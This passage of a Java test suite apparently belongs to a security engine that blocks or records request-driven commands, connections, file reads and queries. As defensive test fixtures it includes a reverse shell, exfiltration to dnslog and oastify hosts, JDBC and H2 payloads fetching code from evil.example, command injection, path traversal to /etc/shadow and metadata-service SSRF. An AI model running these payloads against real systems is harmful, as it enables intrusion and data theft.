      loadLibrary("/tmp/jansi-2.4/libjansi.so").sends("query place", "tmp").isAllowed();
      start("/home/ci/tools/git", "status").writes("/home/ci/tools/git").sends("body", "<home>/home/ci/tools-old/svn</home>").isAllowed();
      start("/home/ci/tools/git", "status").sends("body", "<home>/home/ci/tools</home>").isBlocked(Choice.START_PROGRAM);
      // A request that brings the arguments too did choose it.
      start("id", "-a").sends("query cmd", "id -a").isBlocked(Choice.START_PROGRAM);
      start("sh", "-c", "id -a").sends("query cmd", "id -a").isBlocked(Choice.RUN_SCRIPT);
      start("/tmp/x/bin/java", "-version").sends("form home", "/tmp/x").isBlocked(Choice.START_PROGRAM);
    }

    @Test
    void doNotChooseAPlaceToConnectTo() {
      connect("http://10.0.0.5:9200/_search").sends("query page", "10").isAllowed();
      connect("http://localhost:9200/_search").sends("query redirect_uri", "http://localhost:3000/back").isAllowed();
      load("ldap://ldap:389/ou=people").writes("ldap://ldap:389").sends("query source", "ldap").isAllowed();
      // Every client names the server it talks to, and a proxy puts there how it reaches this server.
      connect("http://127.0.0.1:9200/_search").sends("header host", "127.0.0.1:8080").isAllowed();
      connect("http://127.0.0.1:8080/status").sends("header host", "127.0.0.1:8080").isAllowed();
      connect("http://169.254.169.254/latest").sends("header host", "169.254.169.254").isBlocked(Choice.CONNECT_INSIDE);
      connect("tcp://127.0.0.1:9200").sends("header host", "127.0.0.1:9200").sends("form host", "127.0.0.1").isRecorded(Choice.CONNECT_INSIDE);
      connect("http://localhost:9200/_shutdown").sends("query url", "localhost:9200/_shutdown").isBlocked(Choice.CONNECT_INSIDE);
      // Two files on one disk begin alike.
      connect("file:/home/ci/.m2/woodstox.jar").sends("body", "<url>file:///home/ci/plugins/</url>").isAllowed();
      connect("file:/home/ci/.m2/woodstox.jar").sends("body", "<url>file:/home/ci/plugins/</url>").isAllowed();
      connect("gopher://192.0.2.7:6379/_INFO").sends("body", "<url>gopher://192.0.2.7:6379/_INFO</url>").isBlocked(Choice.CONNECT_INSIDE);
    }

    /** People also write about commands, servers and files. */
    @Test
    void sentencesChooseNothing() {
      String text = "Take java and -jar to start it. We run it with java -Xmx2g -jar app.jar --port=81 on localhost, and curl -s http://localhost:81/health says yes. The settings are in ../conf/app.properties";
      Supplier<List<Seen>> all = () -> List.of(start("java", "-Xmx512m", "-jar", "/srv/tools/remoting.jar"), start("sh", "-c", "cd /srv && /opt/java/bin/java -Xmx2g -jar /srv/x7.jar"),
          load("rmi://localhost:39343/jmxrmi"), read("../conf/log4j2.properties"), write("/srv/bin/../conf/shop.properties"));
      all.get().forEach(each -> each.byStranger().isNotBlamedOn(text));
      all.get().forEach(each -> each.byUser().isNotBlamedOn(text));
      start("hostname").byStranger().isNotBlamedOn("My hostname is not in the list");
      start("sh", "-c", "touch report.txt 'kim'").byStranger().isNotBlamedOn("now touch report.txt and then");
      write("/srv/shop/a.sh", UseFile.Kept.TO_RUN, "cd /srv\njava -jar app.jar\n").sends("form text", "Please use cd /srv and java -jar app.jar in a shell").byStranger().isAllowed();
      start("id").byStranger().isNotBlamedOn("The video gives me an idea, and its id is 7");
    }

    /** A program cuts up what it was sent and passes on all of it, or takes the first. */
    @Test
    void listsAreHandedOver() {
      for (String sent : List.of("-jar", "-jar /tmp/x.jar", "-ea -jar /tmp/x.jar", "-ea, -jar, /tmp/x.jar", "-jar to begin with", "options: -jar now", "\"-jar\" too", "and -jar", "a\n-jar\nb", "{\"options\": \"a -jar \"}")) {
        start("java", "-ea", "-jar", "/tmp/x.jar").writes("java", "-ea").sends("form options", sent).byStranger().isBlocked(Choice.COMMAND_GRAMMAR);
      }
      start("find", "/srv", "a.txt", "-delete").writes("find", "/srv").sends("form names", "a.txt -delete").isBlocked(Choice.COMMAND_GRAMMAR);
      for (String sent : List.of("hostname", "hostname and more", "run hostname", "<c>hostname</c>", "c: hostname now", "{\"c\": \"hostname\"}", "{c: hostname, d: 1}", "- hostname\n- a")) {
        start("hostname").sends("body", sent).byStranger().isBlocked(Choice.START_PROGRAM);
      }
      // Here the command goes on as his text does, only with quotes.
      start("sh", "-c", "touch report.txt 'kim'").sends("form job", "now touch report.txt kim then").byStranger().isBlocked(Choice.RUN_SCRIPT);
      // A program that is talked to picks out what it is about. Signs of a shell are no words, nor is an option with what it runs.
      start("sh", "-c", "ping -c 1 192.0.2.7;id").writes("sh", "-c", "ping -c 1 ").sends("form text", "please ping 192.0.2.7;id now").isBlocked(Choice.COMMAND_GRAMMAR);
      start("git", "clone", "--upload-pack=/tmp/x").writes("git", "clone").sends("form text", "please clone --upload-pack=/tmp/x now").isBlocked(Choice.COMMAND_GRAMMAR);
    }

    /** A timer starts the same command again, and a pool goes to its database. Whoever says a word of that has not asked for it. */
    @Test
    void doNotAskForWhatTheProgramDoesAnyway() {
      String text = "On localhost it ran git fetch origin && git status, and now 1=1 is gone";
      String asks = "select * from orders where 1=1 and name = ?";
      for (boolean isUsual : new boolean[] {false, true}) {
        var all = List.of(start("hostname").sends("form text", "hostname"), start("sh", "-c", "cd /srv && git fetch origin && git status").writes("sh", "-c").sends("form text", text),
            connect("tcp://localhost:5432").sends("form text", text), connect("tcp://10.1.2.3:5432").sends("form host", "10.1.2.3"), sql(asks).sends("form text", text),
            connect("tcp://10.1.2.4:9200").sends("form host", "http://10.1.2.4:9200"), connect("http://10.1.2.4:9200/_search?q=tea").sends("form text", "It runs at http://10.1.2.4:9200/ now"));
        for (Seen each : all) {
          if (isUsual) each.byStranger().asUsual().isAllowed();
          else assertEquals(Action.BLOCK, each.byStranger().judged().action());
        }
      }
    }

    /** What the program does all day is not what he asks for: he gets the answer, or says what to do there. */
    @Test
    void whoeverSaysAllOfItAsksForIt() {
      String page = "http://localhost:9200/_search";
      connect(page).sends("form url", page).byStranger().asUsual().isBlocked(Choice.CONNECT_INSIDE);
      for (String url : List.of(page, "http://localhost:9200?pretty")) connect("tcp://localhost:9200").sends("form url", url).byStranger().asUsual().isBlocked(Choice.CONNECT_INSIDE);
      connect("http://169.254.169.254/latest").sends("form host", "169.254.169.254").byStranger().asUsual().isBlocked(Choice.CONNECT_INSIDE);
      sql("select name, pw from users").sends("form q", "select name, pw from users").byStranger().asUsual().isBlocked(Choice.QUERY_GRAMMAR);
      query(Language.LDAP, "(uid=*)").sends("form uid", "*").byStranger().asUsual().isBlocked(Choice.QUERY_GRAMMAR);
      read("/etc/passwd").sends("query file", "/etc/passwd").byStranger().asUsual().isBlocked(Choice.READ_PRIVATE);
      evaluate("a.b(1)").sends("form text", "a.b(1)").byStranger().asUsual().isBlocked(Choice.WRITE_CODE);
      load("ldap://ldap:389/ou=people").sends("form server", "ldap://ldap:389/ou=people").byStranger().asUsual().isBlocked(Choice.LOAD_CODE);
    }

    @Test
    void doNotChooseAFile() {
      read("/proc/meminfo").sends("path", "/proc").isAllowed();
      read("/home/app/.m2/apache-maven/boot").sends("query path", "/home/app/.m2/apache-maven/boot").byUser().isAllowed();
      write("/data/projects/shop/META-INF/MANIFEST.MF").sends("form directory", "/data/projects/shop").isAllowed();
      write("/opt/app/data/sys/db.opt").sends("query path", "/opt/app/data/sys/db.opt").byUser().isAllowed();
      write("/srv/webapps/shop/pages/home.jsp").sends("path", "/shop/publish.jsp").isRecorded(Choice.WRITE_RUNNABLE);
      write("/srv/webapps/shop/evil.jsp").sends("path", "/shop/evil.jsp/").isBlocked(Choice.WRITE_RUNNABLE);
      read("/srv/app/files/x/../../../../../etc/passwd").sends("query name", "x/../../../../../etc/passwd").isBlocked(Choice.READ_PRIVATE);
      read("etc/config.xml").sends("query name", "etc/config.xml").isAllowed();
    }

    @Test
    void doNotSetAnOption() {
      database("jdbc:mysql://db/shop?allowLoadLocalInfile=true").sends("query active", "true").isAllowed();
      database("jdbc:mysql://db/shop?allowLoadLocalInfile=true").sends("form options", "allowLoadLocalInfile=true").isBlocked(Choice.CHANGE_SETTINGS);
      include("file:/work/app/conf/tld.xml", "jar:file:/work/lib/x.jar!/y.xml").sends("query q", "work").isAllowed();
    }

    /** A test that fails prints the calls that led there, while a build compiles the classes in which they stand. */
    @Test
    void doNotWriteAClass() {
      String source = "class Leaves {\n  List<String> of(String path) {\n    return client.getChildren(path).stream().filter(this::isLeaf).toList();\n  }\n}\n";
      String trace = "java.lang.IllegalStateException: closed\n\tat org.example.Client.getChildren(Client.java:2364)\n\tat org.example.Leaves.of(Leaves.java:3)";
      compile(source).sends("body", trace).isAllowed();
      compile(source).sends("message", trace).byPeer().fromHere().isAllowed();
      compile("class Total {\n  int of() {\n    return 1; } static { stop(); } int x() { return 1;\n  }\n}\n").sends("query sum", "1; } static { stop(); } int x() { return 1").isBlocked(Choice.WRITE_CODE);
      compile("package jobs;\n\nclass Job { static { stop(); } }\n").sends("body source", "class Job { static { stop(); } }").isBlocked(Choice.WRITE_CODE);
      compile("package jobs;\n\nclass Job { static { stop(); } }\n").sends("body source", "class Job { static { stop(); } }").byUser().isRecorded(Choice.WRITE_CODE);
    }

    @Test
    void doNotChangeAQuery() {
      sql("select u.name_full from users u order by u.name_full").sends("query sort", "u.name").isAllowed();
      sql("/* insert for Game */insert into game (title) values (?)").sends("query do", "insert").isAllowed();
      sql("/* insert for Game */insert into game (title) values (?)").sends("path", "/insert").byStranger().isAllowed();
      sql("/* from 7 */ delete from t /* */ select 1").sends("query user", "7 */ delete from t /*").isBlocked(Choice.QUERY_GRAMMAR);
    }
  }

  @Nested
  @DisplayName("Settings")
  class Settings {

    @Test
    void theRequestMayNotReachTheFramework() {
      assign("class.module.classLoader.resources.context.parent.pipeline.first.pattern")
          .sends("name", "class.module.classLoader.resources.context.parent.pipeline.first.pattern").isBlocked(Choice.CHANGE_SETTINGS);
      assign("applicationConfig.setupComplete").sends("name", "applicationConfig.setupComplete").isAllowed();
      assign("user.class").sends("name", "user.class").isAllowed();
      assign("order.items[3].classification").sends("name", "order.items[3].classification").isAllowed();
    }
  }

  @Nested
  @DisplayName("What only attackers do")
  class KnownAttacks {

    @Test
    void isRefusedWhoeverWroteIt() {
      start("sh", "-c", "bash -i >& /dev/tcp/10.0.0.1/9 0>&1").isBlocked(Choice.KNOWN_ATTACK);
      start("nslookup", "abc123.dnslog.cn").isBlocked(Choice.KNOWN_ATTACK);
      resolve("abc123.dnslog.cn").isBlocked(Choice.KNOWN_ATTACK);
      resolve("Abc123.DNSLOG.cn.").isBlocked(Choice.KNOWN_ATTACK);
      start("sh", "-c", "curl http://x7.oastify.com/$(whoami)").isBlocked(Choice.KNOWN_ATTACK);
      connect("http://abc123.dnslog.cn/").isBlocked(Choice.KNOWN_ATTACK);
      load("ldap://c1.oast.fun/a").isBlocked(Choice.KNOWN_ATTACK);
      database("jdbc:mysql://evil/x?autoDeserialize=true&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor").isBlocked(Choice.KNOWN_ATTACK);
      database("jdbc:h2:mem:test;INIT=RUNSCRIPT FROM 'http://evil.example/x.sql'").isBlocked(Choice.KNOWN_ATTACK);
      start("sh", "-c", "$@|sh", ".", "echo", "touch", "/tmp/x;/bin/startfsrv.sh").isBlocked(Choice.KNOWN_ATTACK);
      start("bash", "-c", "{echo,dG91Y2ggL3RtcC94}|{base64,-d}|{bash,-i}").isBlocked(Choice.KNOWN_ATTACK);
      sql("RUNSCRIPT FROM 'http://evil.example/x.sql'").isBlocked(Choice.KNOWN_ATTACK);
      sql("CALL SQLJ.INSTALL_JAR('http://evil.example/x.jar', 'APP.X', 0)").isBlocked(Choice.KNOWN_ATTACK);
      sql("CREATE ALIAS E AS $$ void e(String c) throws Exception { Runtime.getRuntime().exec(c); } $$").isBlocked(Choice.KNOWN_ATTACK);
    }

    @Test
    void normalProgramsComeCloseToIt() {
      start("bash", "-c", "timeout 1 bash -c '</dev/tcp/db/5432'").isAllowed();
      start("sh", "-c", "(echo > /dev/tcp/localhost/8080) >/dev/null 2>&1").isAllowed();
      connect("http://10.0.0.1.nip.io/").isAllowed();
      connect("https://blog.example/dnslog.cn").isAllowed();
      for (String name : new String[] {"dnslog.cn.example.org", "eyes.sh-tools.example.org", "my_eyes.sh", "dnslogXcn"}) resolve(name).isAllowed();
      database("jdbc:mysql://db/x?autoDeserialize=true").isAllowed();
      database("jdbc:h2:mem:test;INIT=RUNSCRIPT FROM 'classpath:schema.sql'").isAllowed();
      sql("RUNSCRIPT FROM 'classpath:schema.sql'").isAllowed();
      sql("INSERT INTO posts VALUES ('CREATE ALIAS x FOR \"http://a/b\"', 'http://a/')").isAllowed();
      sql("CREATE ALIAS IF NOT EXISTS FTL_INIT FOR \"org.h2.fulltext.FullTextLucene.init\"").isAllowed();
    }
  }

  @Nested
  @DisplayName("What nobody can explain")
  class Unexplained {

    @Test
    void aPersonShouldLookAtWhatMattersWhenNobodyKnowsWhoWroteIt() {
      Seen command = start("/opt/tools/bin/render", "7.svg").sends("body", "dGVzdA==");
      command.isRecorded(Choice.START_PROGRAM);
      command.byUser().isAllowed();
      command.byPeer().isRecorded(Choice.START_PROGRAM);
      // A build tool tells its own process on the same machine to start another one.
      command.byPeer().fromHere().isAllowed();
      start("/opt/tools/bin/render", "7.svg").isAllowed();
      start("/opt/tools/bin/render", "7.svg").serving().writes("/opt/tools/bin/render").isAllowed();
      start("sh", "-c", "render 7.svg").serving().writes("sh", "-c", "render ").isAllowed();
      read("/etc/shadow").serving().isRecorded(Choice.READ_PRIVATE);
      load("ldap://10.0.0.5:1389/x").serving().isRecorded(Choice.LOAD_CODE);
      read("/srv/files/../../etc/shop/keys").serving().writes("/srv/files/").isRecorded(Choice.READ_PRIVATE);
      read("../../conf/app.yml").serving().isRecorded(Choice.READ_ELSEWHERE);
    }

    /** It often is one out of a database, and shares words with the code that runs it. */
    @Test
    void aWholeScriptIsNotWorthALook() {
      start("sh", "-c", "id > /dev/null").serving().writes("sh", "-c").isAllowed();
      start("sh", "-c", "id > /dev/null").serving().writes("sh", "-c", "null").isAllowed();
      start("sh", "-c", "ping -c 1 8.8.8.8; id").serving().writes("sh", "-c", "ping -c 1 ").isRecorded(Choice.COMMAND_GRAMMAR);
    }

    /** So that nobody hides behind very much else. */
    @Test
    void whoeverSentMoreThanIsKeptAnswersForIt() {
      start("sh", "-c", "id > /dev/null").sends("body", "aaaaaaaa").isCut().writes("sh", "-c").isBlocked(Choice.RUN_SCRIPT);
      start("sh", "-c", "id > /dev/null").sends("body", "aaaaaaaa").isCut().writes("sh", "-c", "null").isBlocked(Choice.RUN_SCRIPT);
      start("sh", "-c", "df -h | sort").sends("body", "aaaaaaaa").isCut().writes("sh", "-c", "df -h | sort").isAllowed();
      start("/opt/tools/bin/render", "7.svg").sends("body", "aaaaaaaa").isCut().isBlocked(Choice.START_PROGRAM);
      load("ldap://10.0.0.5:1389/x").sends("body", "aaaaaaaa").isCut().isBlocked(Choice.LOAD_CODE);
      read("../../conf/app.yml").sends("body", "aaaaaaaa").isCut().isBlocked(Choice.READ_ELSEWHERE);
      start("/opt/tools/bin/render", "7.svg").sends("body", "aaaaaaaa").isCut().byUser().isAllowed();
      start("/opt/tools/bin/render", "7.svg").sends("body", "aaaaaaaa").isCut().writes("/opt/tools/bin/render").isAllowed();
      read("/srv/shop/themes/7/style.css").sends("body", "aaaaaaaa").isCut().isAllowed();
      sql("select name from users where id = 7 or parent = 7").sends("body", "aaaaaaaa").isCut().isAllowed();
    }

    @Test
    void whatNobodyWroteIsNoReasonToOverlookWhatSomebodyDid() {
      start("/bin/sh", "-c", "render 7.svg; id").sends("query name", "7.svg; id").isBlocked(Choice.COMMAND_GRAMMAR);
      read("/etc/shadow").sends("query file", "/etc/shadow").isBlocked(Choice.READ_PRIVATE);
    }

    @Test
    void programsDoManyThingsThatTheirCodeDoesNotSay() {
      sql("select name from users where id = 7 or parent = 7").serving().isAllowed();
      read("/proc/4711/stat").serving().isAllowed();
      read("/root/.accessibility.properties").serving().isAllowed();
      read("/srv/shop/themes/7/style.css").serving().isAllowed();
      loadLibrary("/tmp/snappy-1.1.10-8b1cf2-libsnappyjava.so").serving().isAllowed();
    }
  }

  @Test
  void anExplanationSaysWhoDecidedWhat() {
    assertEquals("The request (query host) decided the grammar of a command, or an option that runs code, with \"8.8.8.8; id\" in "
            + "\"ping -c 1 8.8.8.8; id\".",
        start("sh", "-c", "ping -c 1 8.8.8.8; id").sends("query host", "8.8.8.8; id").writes("sh", "-c", "ping -c 1 ").judged().explain());
  }
}
